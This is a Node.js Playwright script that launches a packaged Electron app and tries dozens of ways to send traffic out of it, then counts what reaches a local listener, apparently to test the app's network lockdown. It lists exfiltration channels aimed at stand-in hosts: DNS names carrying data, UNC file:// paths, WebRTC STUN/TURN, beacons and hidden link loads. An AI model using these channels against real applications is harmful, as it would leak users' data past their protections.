// Starts the packaged app and, from inside it, makes traffic on purpose.
// usage: node ways-out.mjs <control|page> <exe> <repo>   control = the app's main process; page = page code only
import {createRequire} from 'node:module'; import dgram from 'node:dgram'; import net from 'node:net'; import fs from 'node:fs'; import os from 'node:os'; import path from 'node:path';
const [mode,exe,repo]=process.argv.slice(2); const {_electron}=createRequire(path.resolve(repo)+'/package.json')('playwright');
const ip=Object.values(os.networkInterfaces()).flat().find(a=>a.family==='IPv4'&&!a.internal)?.address; const far='192.0.2.77';
let udp=0,tcp=[]; const u=dgram.createSocket('udp4'); u.on('message',()=>udp++); await new Promise(r=>u.bind(0,ip,r));
const s=net.createServer(c=>{c.on('error',()=>{});c.once('data',d=>{tcp.push(d.toString('latin1').split('\r')[0].replace(/[^ -~]/g,'.').slice(0,60));c.end('HTTP/1.1 200 OK\r\nContent-Length: 1\r\nAccess-Control-Allow-Origin: *\r\n\r\nx')})}); await new Promise(r=>s.listen(0,ip,r));
const U=u.address().port,T=s.address().port; const R={mode}; const prof=fs.mkdtempSync(path.join(os.tmpdir(),'ss-'));
const app=await _electron.launch({executablePath:exe,args:['--user-data-dir='+prof,...(process.env.EXTRA_ARGS?[process.env.EXTRA_ARGS]:[])],timeout:60000,...(process.env.SANDBOX?{chromiumSandbox:true}:{})});
try{ const p=await app.firstWindow(); await p.waitForURL(/^file:/); await p.locator('#tab-vault').waitFor();
if(mode==='control') R.main=await app.evaluate(async(_,[ip,T,U,far])=>{const b=n=>process.getBuiltinModule('node:'+n);const o={};
  await new Promise(r=>{const c=b('net').connect(T,ip,()=>{o.tcp='connected';c.resume();c.write('main-process control\r\n')});c.on('error',e=>{o.tcp=e.code;r()});c.on('close',r)});
  const d=b('dgram').createSocket('udp4');await new Promise(r=>d.send('x',U,ip,r));await new Promise(r=>d.send('x',9,far,r));d.close();
  await new Promise(r=>b('dns').lookup('ss-control-secret.example.com',e=>{o.dns=e?e.code:'answer';r()}));return o},[ip,T,U,far]);
else { R.page=await p.evaluate(async([ip,T,U,far])=>{const o={},w=ms=>new Promise(r=>setTimeout(r,ms));const b=`http://${ip}:${T}/`;
  const t=async(n,f)=>{try{o[n]=String(await Promise.race([f(),w(4000).then(()=>'no result')]))}catch(e){o[n]='blocked '+e.name}};
  const el=(tag,a)=>{const e=document.createElement(tag);Object.assign(e,a);document.body.append(e);return e};
  await t('fetch',()=>fetch(b+'fetch').then(()=>'SENT')); await t('fetchNoCors',()=>fetch(b+'nocors',{mode:'no-cors',keepalive:true}).then(()=>'SENT'));
  await t('websocket',()=>new Promise(r=>{const x=new WebSocket(b.replace('http','ws'));x.onopen=()=>r('SENT');x.onerror=()=>r('blocked')}));
  await t('beacon',async()=>navigator.sendBeacon(b+'beacon')); await t('eventsource',()=>new Promise(r=>{const x=new EventSource(b+'es');x.onopen=()=>r('SENT');x.onerror=()=>r('blocked')}));
  await t('webtransport',()=>new WebTransport(`https://${ip}:${U}/`).ready.then(()=>'SENT'));
  for(const rel of ['dns-prefetch','preconnect','prefetch','preload','modulepreload','stylesheet','icon','manifest'])el('link',{rel,href:b+rel,as:'script'});
  // Names carry their own data out, so each kind of link gets its own name.
  for(const rel of ['dns-prefetch','preconnect','prefetch','stylesheet'])el('link',{rel,href:`https://ss-${rel}-secret.example.com/`}); el('img',{src:'https://ss-img-secret.example.com/'}); el('a',{href:'https://ss-anchor-secret.example.com/',textContent:'x'});
  el('img',{src:b+'img'});el('audio',{src:b+'audio',preload:'auto'});el('iframe',{src:b+'iframe'});el('object',{data:b+'object'});el('script',{src:b+'script'});el('iframe',{srcdoc:`<img src="${b}srcdoc">`});
  el('div',{style:`background:url(${b}css)`}); await t('worker',async()=>{const x=new Worker(URL.createObjectURL(new Blob([`fetch('${b}worker')`])));await w(500);return 'started'});
  await t('open',async()=>String(window.open(b+'open'))); const f=el('form',{action:b+'form',method:'post',target:'_blank'});f.submit();
  // Windows opens file://host/ paths over its own file-sharing service.
  await t('unc',()=>new Promise(r=>{const i=el('img',{});i.onload=()=>r('SENT');i.onerror=()=>r('blocked');i.src=`file://${far}/share/x.png`})); el('iframe',{src:`file://${far}/share/x.html`}); await t('uncFetch',()=>fetch(`file://${far}/share/y`).then(()=>'SENT'));
  const rtc=async(iceServers,make)=>{const W=make?make():window;const c=new W.RTCPeerConnection({iceServers});c.createDataChannel('x');const cs=[];c.onicecandidate=e=>e.candidate&&cs.push(e.candidate.type+'/'+e.candidate.protocol);await c.setLocalDescription(await c.createOffer());
    // Also offer a remote candidate, so the app tries to reach a peer without any server.
    await w(2500);c.close();return cs.join(',')||'no candidates'};
  const cred={username:'u',credential:'p'};
  await t('stunUdp',()=>rtc([{urls:`stun:${ip}:${U}`}])); await t('turnUdp',()=>rtc([{urls:`turn:${ip}:${U}?transport=udp`,...cred}])); await t('turnTcp',()=>rtc([{urls:`turn:${ip}:${T}?transport=tcp`,...cred}])); await t('turnsTcp',()=>rtc([{urls:`turns:${ip}:${T}?transport=tcp`,...cred}]));
  await t('stunName',()=>rtc([{urls:'stun:ss-stun-secret.example.com:3478'}])); await t('stunFrame',()=>rtc([{urls:`stun:${ip}:${U}`}],()=>el('iframe',{}).contentWindow));
  await t('directPeer',async()=>{const c=new RTCPeerConnection(),d=new RTCPeerConnection();c.createDataChannel('x');await c.setLocalDescription(await c.createOffer());await d.setRemoteDescription(c.localDescription);await d.setLocalDescription(await d.createAnswer());await c.setRemoteDescription(d.localDescription);
    for(const [q,pt,x] of [['udp',U,''],['tcp',T,' tcptype passive']])await c.addIceCandidate({candidate:`candidate:1 1 ${q} 2122260223 ${ip} ${pt} typ host${x}`,sdpMid:'0',sdpMLineIndex:0});await w(3000);const v=c.iceConnectionState;c.close();d.close();return v});
  return o},[ip,T,U,far]);
 // Links handed to the system: the browser or mail program would then use the network.
 for(const href of [`http://${ip}:${T}/nav`,`file://${far}/share/nav.html`,'mailto:probe@example.com?body=x','songsealprobe:x']){ for(const how of ['top','frame']) await p.evaluate(([h,w])=>{const a=document.createElement('a');a.href=h;if(w==='frame'){const f=document.createElement('iframe');f.name='pf'+Math.random();document.body.append(f);a.target=f.name}document.body.append(a);a.click()},[href,how]).catch(()=>{}); await p.waitForTimeout(700) }
 R.urlAfter=p.url().slice(0,7)+(p.url().startsWith('file:///')?'/':' OUTSIDE'); }
await p.waitForTimeout(1500);
}catch(e){R.error=e.message.slice(0,300)} R.received={udpPackets:udp,tcp}; R.listener={ip,T,U};
console.log(JSON.stringify(R)); await Promise.race([app.close(),new Promise(r=>setTimeout(r,4000))]); process.exit();
